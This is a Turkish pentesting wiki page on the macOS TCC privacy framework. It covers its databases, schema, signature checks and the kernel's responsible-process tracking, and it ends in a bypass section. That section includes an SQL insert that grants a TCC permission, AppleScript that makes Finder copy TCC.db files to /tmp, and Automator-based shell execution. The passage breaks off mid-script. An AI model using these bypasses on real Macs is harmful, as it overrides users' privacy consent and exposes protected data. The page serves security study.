# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Temel Bilgiler**

**TCC (Şeffaflık, Rıza ve Denetim)** , uygulama izinlerini düzenlemeye odaklanan bir güvenlik protokolüdür. Temel görevi **konum servisleri, kişiler, fotoğraflar, mikrofon, kamera, erişilebilirlik ve tam disk erişimi** gibi hassas özellikleri korumaktır. Uygulamaların bu öğelere erişmesine izin vermeden önce kullanıcının açık rızasını zorunlu kılarak TCC, gizliliği ve kullanıcıların verileri üzerindeki denetimini artırır.

Uygulamalar korumalı özelliklere erişmek istediğinde kullanıcılar TCC ile karşılaşır. Bu, kullanıcıların **erişimi onaylamasına veya reddetmesine** olanak tanıyan bir istemle gösterilir. Ayrıca TCC, belirli dosyalara erişim izni vermek için **dosyaları bir uygulamaya sürükleyip bırakma** gibi doğrudan kullanıcı eylemlerini de destekler; böylece uygulamaların yalnızca açıkça izin verilen öğelere erişmesi sağlanır.

![Örnek bir TCC istemi](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** , `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` konumunda bulunan ve mach hizmetini `com.apple.tccd.system` kaydederek `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` içinde yapılandırılan **arka plan programı** tarafından yönetilir.

Oturum açmış her kullanıcı için çalışan ve `/System/Library/LaunchAgents/com.apple.tccd.plist` içinde tanımlanan bir **kullanıcı kipinde tccd** vardır; bu program `com.apple.tccd` ve `com.apple.usernotifications.delegate.com.apple.tccd` mach hizmetlerini kaydeder.

Burada tccd'nin sistem ve kullanıcı olarak çalıştığını görebilirsiniz:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

İzinler üst uygulamadan **devralınır** ve **izinler** , **Bundle ID** ile **Geliştirici Kimliği** temel alınarak **izlenir**.

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC Veritabanları

İzinler ve retler daha sonra bazı TCC veritabanlarında saklanır:

- Sistem genelindeki veritabanı **`/Library/Application Support/com.apple.TCC/TCC.db`** konumundadır.
  - Bu veritabanı **SIP tarafından korunur**; dolayısıyla yalnızca SIP korumasını aşan bir işlem buraya yazabilir.
- Kullanıcı başına tercihler için kullanılan kullanıcı TCC veritabanı **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** konumundadır.
  - Bu veritabanı korumalıdır; bu nedenle yalnızca Tam Disk Erişimi gibi yüksek TCC ayrıcalıklarına sahip işlemler buraya yazabilir (ancak SIP tarafından korunmaz).

> [!WARNING]
> Önceki veritabanları okuma erişimi açısından da **TCC tarafından korunur**. Bu nedenle, TCC ayrıcalıklı bir işlemden erişmediğiniz sürece normal kullanıcı TCC veritabanınızı **okuyamazsınız** .
>
> Ancak bu yüksek ayrıcalıklara (ör. **Tam Disk Erişimi** veya **`kTCCServiceEndpointSecurityClient`**) sahip bir işlemin kullanıcı TCC veritabanına yazabileceğini unutmayın.

- **Üçüncü** bir TCC veritabanı da **`/var/db/locationd/clients.plist`** konumunda bulunur ve **konum servislerine erişmesine** izin verilen istemcileri belirtir.
- **`/Library/Application Support/com.apple.TCC/REG.db`** , kayıtlı TCC veritabanı yollarını tutar. Kullanıcı veritabanı önceden yerleştirilmişse kayıtlı olmadığı sürece reddedilebilir; bu yolu bilmek tek başına iki veritabanından herhangi birine erişim sağlamaz.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** , yönetilen Gizlilik Tercihleri Politikası Denetimi (PPPC) kararlarını içerir. Bir uygulamanın yönetilen izni olduğu hâlde bu izin normal `access` satırlarında görünmüyorsa burayı kontrol edin.<sup>[[7]](#references)</sup>
- SIP tarafından korunan (ancak herkes tarafından okunabilen) **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** dosya, TCC istisnası gerektiren uygulamaların izin listesidir.

> [!TIP]
> **iOS** 'teki TCC veritabanı **`/private/var/mobile/Library/TCC/TCC.db`** konumundadır.

> [!TIP]
> **Bildirim merkezi arayüzü** , **sistem TCC veritabanında değişiklikler** yapabilir:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Ancak kullanıcılar **kuralları sıfırlayabilir** ; **`tccutil`** komut satırı aracının belgelenmiş bir sorgulama işlemi yoktur.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Veritabanlarını sorgulama

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Her iki veritabanını da kontrol ederek bir uygulamanın izin verdiği, reddettiği veya henüz sahip olmadığı (uygulama isteyecektir) izinleri görebilirsiniz.

- **`service`** , TCC **izin** dizesinin gösterimidir
- **`client`** , izinlerin verildiği **paket kimliği** veya **ikili dosyanın yolu** dur
- **`client_type`** , bunun bir Paket Tanımlayıcısı (0) mı yoksa mutlak yol (1) mı olduğunu belirtir

<details>

<summary>Mutlak yol ise nasıl çalıştırılır?</summary>

Şuna benzer bir plist ile **`launctl load you_bin.plist`** komutunu çalıştırmanız yeterlidir:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** farklı değerler alabilir: reddedildi (0), bilinmiyor (1), izin verildi (2) veya sınırlı (3).
- **`auth_reason`** şu değerleri alabilir: Hata (1), Kullanıcı Onayı (2), Kullanıcı Tarafından Ayarlandı (3), Sistem Tarafından Ayarlandı (4), Hizmet İlkesi (5), MDM İlkesi (6), Geçersiz Kılma İlkesi (7), Kullanım dizesi eksik (8), İstem Zaman Aşımı (9), Ön Kontrol Bilinmiyor (10), Yetkilendirilmiş (11), Uygulama Türü İlkesi (12)
- **csreq** alanı, çalıştırılacak ikili dosyanın nasıl doğrulanacağını ve TCC izinlerinin nasıl verileceğini belirtir:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Tablodaki **diğer alanlar** hakkında daha fazla bilgi için [**bu blog yazısına göz atın**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Uygulamalara **önceden verilmiş izinleri** de `System Preferences --> Security & Privacy --> Privacy --> Files and Folders` üzerinden kontrol edebilirsiniz.

> [!TIP]
> Kullanıcılar **kuralları** **`tccutil`** ile sıfırlayabilir; ancak izinleri sorgulamak için veritabanlarını incelemeleri gerekir.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>TCC izinlerini sıfırlama

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Apple Events göndereni ve hedefi için verilen izinleri belirleme

Otomasyon izni, her uygulamayı denetleme izni değil, **gönderenden hedefe** yönelik bir karardır. Kullanıcı veritabanına erişiminiz varsa, aşağıdaki [Apple Events](macos-apple-events.md) veya Finder iş akışlarını denemeden önce izin verilmiş gönderen/hedef çiftlerini listeleyin. `csreq` göndereni, `indirect_object_code_identity` ise hedefi tanımlar; boş olmayan iki blobdan herhangi birini yukarıdaki `csreq` yöntemiyle çözümleyin.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC imza denetimleri

TCC **veritabanı** , uygulamanın **paket kimliğini** saklar, ancak izin isteyen uygulamanın doğru uygulama olduğundan **emin olmak** için **imzaya** ilişkin **bilgileri** de **saklar** .

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Bu nedenle, aynı adı ve paket kimliğini kullanan diğer uygulamalar, diğer uygulamalara verilmiş izinlere erişemeyecektir.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Yetkilendirmeler ve TCC İzinleri

Bir TCC izni, **Uygulama Korumalı Alanı** kısıtlamalarını geçersiz kılmaz. Korumalı alandaki bir kamera istemcisi `com.apple.security.device.camera` yetkilendirmesine ihtiyaç duyar; Apple bu özelliği Hardened Runtime uygulamaları için de sunar. Bu yetkilendirmelerin hiçbiri, kullanıcıdan ayrıca izin isteyen istemi atlatmaz. Korumalı alan yetkilendirmesini, korumalı alanda çalışmayan her süreç için koşulsuz bir ön koşul olarak görmeyin. Bir istek başarısız olduğunda hem yürütülebilir dosyanın yetkilendirmelerini hem de sorumlu uygulamayı kontrol edin.<sup>[[8]](#references)[[9]](#references)</sup>

Yetkilendirmelerin plist dosyaları olduğunu ve kod imzasının parçası olarak kod imzasında özel yuvalar aracılığıyla ayrıca karma değerlerinin bulunduğunu unutmayın. Bunlar çekirdek kodu tarafından çekirdekte veya kullanıcı modu kodu tarafından `csops(#169)` ya da `csops_audittoken(#170)` kullanılarak sorgulanabilir.

Ancak uygulamaların **erişmek** için **belirli kullanıcı klasörlerine**, örneğin `~/Desktop`, `~/Downloads` ve `~/Documents` klasörlerine, herhangi bir özel **yetkilendirmeye** sahip **olmaları gerekmez** . Sistem erişimi şeffaf bir şekilde yönetir ve gerektiğinde kullanıcıdan **izin ister** .

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apple uygulamaları **izin istemleri göstermez**. **Yetkilendirme** listelerinde **önceden verilmiş haklar** bulunur; bu da **hiçbir zaman açılır pencere göstermeyecekleri** anlamına gelir, **ayrıca** hiçbir **TCC veritabanında** görünmezler. Örneğin:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Bu, Calendar'ın kullanıcıdan anımsatıcılara, takvime ve adres defterine erişim izni istemesini önler.

> [!TIP]
> Yetkilendirmelerle ilgili bazı resmî belgelerin yanı sıra, yetkilendirmeler hakkında resmî olmayan **ilginç bilgilere de** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)ulaşmak mümkündür.

Bazı TCC izinleri şunlardır: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Tümünü tanımlayan herkese açık bir liste yoktur; ancak [**bilinenlerin listesine**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service) göz atabilirsiniz.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Hassas, korunmayan konumlar

- $HOME (kendisi)
- $HOME/.ssh, $HOME/.aws vb.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Kullanıcı İzni / com.apple.macl

Daha önce belirtildiği gibi, **bir dosyayı sürükleyip\&uygulamanın üzerine bırakarak uygulamaya dosya erişimi vermek** mümkündür. Bu erişim herhangi bir TCC veritabanında belirtilmez; dosyanın bir **genişletilmiş** **özniteliği** olarak saklanır. Bu öznitelik, izin verilen uygulamanın UUID'sini **saklar** :<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> İlginçtir ki **`com.apple.macl`** özniteliğini tccd değil, **Korumalı Alan** yönetir.
>
> Ayrıca, bilgisayarınızdaki bir uygulamanın UUID'sine izin veren bir dosyayı başka bir bilgisayara taşırsanız, aynı uygulama farklı UID'lere sahip olacağından bu işlem o uygulamaya erişim izni vermez.

Genişletilmiş öznitelik `com.apple.macl`, diğer genişletilmiş öznitelikler gibi **temizlenemez** ; çünkü **SIP tarafından korunur**. Ancak, [**bu gönderide açıklandığı**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/) gibi, dosyayı **zip’leyerek** , **silip** ardından **zip’ten çıkararak** bu korumayı devre dışı bırakmak mümkündür.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU Sorumlu Süreç Mekanizması

macOS/iOS’ta **sorumlu süreç** mekanizması, bir eylemden hangi sürecin nihai olarak sorumlu olduğunu, alt süreç zincirlerinden geçse bile izlemek için **TCC (Şeffaflık, Onay ve Denetim)** çerçevesinin ve diğer güvenlik sistemlerinin kullandığı kritik bir güvenlik özelliğidir.

TCC izinleri (ör. kamera, mikrofon, konum) denetlerken isteği yapan süreci her zaman doğrudan kontrol etmez. Bunun yerine, gerçek istek bir yardımcı süreçten veya arka plan hizmetinden gelse bile, eylemi başlatan GUI uygulaması olan **sorumlu süreci** kontrol eder.

Bir isteğe gerçekte hangi uygulamanın atfedildiğini belirlemek için, korumalı işlemi başlatırken TCC'nin `AttributionChain` mesajlarını akış olarak izleyin. Bu yöntem, yalnızca API çağrısını yaptığı için yardımcı yürütülebilir dosyaya izin vermekten daha güvenilirdir. Bildirilen kimliği, ilgili `access` satırındaki paket kimliği veya yol ve imzalama gereksinimiyle karşılaştırın.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Sorumlu Süreç Nasıl Belirlenir</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Süreç Yapısı Alanları

XNU'daki her süreçte iki önemli UUID tanımlayıcısı bulunur:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: Sürecin kendi UUID'si (Mach-O ikilisinin `LC_UUID` yükleme komutundan alınır)
- **`p_responsible_pid`**: Sorumlu sürecin PID'si
- **`p_responsible_uuid`**: Sorumlu sürecin UUID'si (süreç sonlandıktan sonra bile korunur)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Sorumlu Süreç Nasıl Belirlenir

1. **Süreç Oluşturulurken (Fork)**

`fork()` veya `posix_spawn()` aracılığıyla yeni bir süreç oluşturulduğunda, sorumlu süreç üst süreçten devralınır (`exec()` sistem çağrısı mevcut `proc` yapısını yeniden kullandığından bu adım burada tekrarlanmaz):

**Konum**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Önemli Noktalar:**
- Alt süreçler, üst sürecin `p_responsible_pid` değerini **devralır**
- Bu, süreç hiyerarşisi boyunca bir **sorumluluk zinciri** oluşturur
- Sorumlu süreç genellikle ilk GUI uygulamasını gösterir

2. **Temel İşlev: `proc_set_responsible_pid()`**

**Konum**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Bu işlevin yaptığı:**
1. Hedef süreçte **sorumlu PID'yi ayarlar**
2. `proc_find()` kullanarak **sorumlu süreci arar** (başvuru sayısını artırır)
3. **UUID'yi kopyalar** : sorumlu sürecin `p_uuid` değerinden hedef sürecin `p_responsible_uuid` değerine
4. `proc_rele()` ile **başvuruyu serbest bırakır** (başvuru sayısını azaltır)

3. **Hem PID hem UUID neden saklanıyor?**

İkisini birlikte saklama yaklaşımı kritik bir sorunu çözer:

| Alan | Amaç | Sorun | Çözüm |
|-------|---------|---------|----------|
| `p_responsible_pid` | Geçerli süreci hızlı bulma | Süreç sonlandıktan sonra PID yeniden kullanılabilir | Etkin süreç aramalarında kullanılır |
| `p_responsible_uuid` | Kalıcı tanımlama | Süreç sonlandırılsa da geçerliliğini korur | Güvenlik kontrolleri ve denetim için kullanılır |

**Sorun**: Sorumlu süreç alt süreçten önce sonlanırsa PID geri dönüştürülüp tamamen farklı bir sürece atanabilir.

**Çözüm**: UUID değişmezdir ve sorumlu olan belirli ikili dosyayı, süreç sonlandıktan sonra bile benzersiz olarak tanımlar.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Süreç oluşturma akışı

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>UUID'nin kaynağı: LC_UUID yükleme komutu

`p_uuid` içinde saklanan UUID, **Mach-O yürütülebilir dosyasının `LC_UUID` yükleme komutundan** gelir:

1. **Derleme zamanı**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Çalışma Süresi**

**Konum**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **İşlem Yapısında Saklanır**

**Konum**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Konum**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC Yetki Yükseltme ve Atlatmalar

### <span class="translation-source-anchor" id="insert-into-tcc"></span>TCC'ye Ekleme

Bir noktada TCC veritabanına yazma erişimi elde etmeyi başarırsanız, bir kayıt eklemek için aşağıdakine benzer bir şey kullanabilirsiniz (yorumları kaldırın):

<details>

<summary>TCC'ye Ekleme Örneği</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>TCC Yükleri

TCC izinlerine sahip bir uygulamanın içine girmeyi başardıysanız, bunları kötüye kullanmak için TCC yüklerinin bulunduğu şu sayfaya göz atın:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="apple-events"></span>Apple Etkinlikleri

Apple Events hakkında şuradan bilgi edinin:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Otomasyon (Finder) ile FDA\*

Otomasyon izninin TCC adı şudur: **`kTCCServiceAppleEvents`**\
Bu özel TCC izni, TCC veritabanında **yönetilebilecek uygulamayı** da belirtir (yani izin, her şeyi yönetmeye olanak tanımaz).

**Finder** , **her zaman FDA'ya sahip olan** bir uygulamadır (kullanıcı arayüzünde görünmese bile); dolayısıyla üzerinde **Otomasyon** ayrıcalıklarınız varsa, ayrıcalıklarını kötüye kullanarak **bazı işlemleri yapmasını** sağlayabilirsiniz.\
Bu durumda uygulamanızın **`com.apple.Finder`** üzerinde **`kTCCServiceAppleEvents`** iznine ihtiyacı olur.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Bildirilen bir yazma yöntemi varyantında, Finder'a giden bir Otomasyon yolu mevcutken Finder'a kullanıcı **`com.apple.TCC` dizinini yeniden adlandırması** söylenir. Yeniden adlandırılan yoldaki veritabanı daha sonra bir hazırlık dizinine kopyalanır, burada değiştirilir, geri kopyalanır ve dizinin adı eski hâline getirilir. Yeni `kTCCServiceAppleEvents` satırı, gönderen ikili dosyayı ve Finder'ı, kod gereksinimleriyle birlikte **her ikisini de** tanımlamalıdır; hedef kimliği olmadan gönderene izin vermek eşdeğer değildir. Bu teknik yola bağlıdır; bu nedenle Finder Otomasyonu'nun tek başına veritabanına gelişigüzel yazma olanağı sağladığını varsaymak yerine hedef macOS sürümünde doğrulayın.<sup>[[11]](#references)</sup>

> [!WARNING]
> Bu izinle **Finder'dan TCC tarafından kısıtlanan klasörlere erişmesini** ve dosyaları size vermesini isteyebilirsiniz; ancak bildiğim kadarıyla, FDA erişimini tamamen kötüye kullanmak için Finder'a **istediğiniz kodu çalıştırtamazsınız** .
>
> Bu nedenle, FDA'nın tüm olanaklarını kötüye kullanamazsınız.

Finder üzerinde Otomasyon ayrıcalıkları almak için çıkan TCC istemi:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> **Automator** uygulamasının TCC izni **`kTCCServiceAppleEvents`** olduğundan, Finder gibi **herhangi bir uygulamayı denetleyebileceğini** unutmayın. Dolayısıyla Automator'ı denetleme iznine sahipseniz, aşağıdaki gibi bir kodla **Finder** 'ı da denetleyebilirsiniz:

<details>

<summary>Automator içinde bir kabuk açma</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Aynısı **Script Editor uygulaması** için de geçerlidir; Finder'ı denetleyebilir, ancak bir AppleScript kullanarak ona bir betik çalıştırmasını zorlayamazsınız.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Otomasyon (SE) ile bazı TCC izinleri

**System Events Klasör Eylemleri oluşturabilir ve Klasör Eylemleri bazı TCC klasörlerine (Masaüstü, Belgeler ve İndirilenler) erişebilir** ; bu nedenle aşağıdaki gibi bir betik bu davranışı kötüye kullanmak için kullanılabilir:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
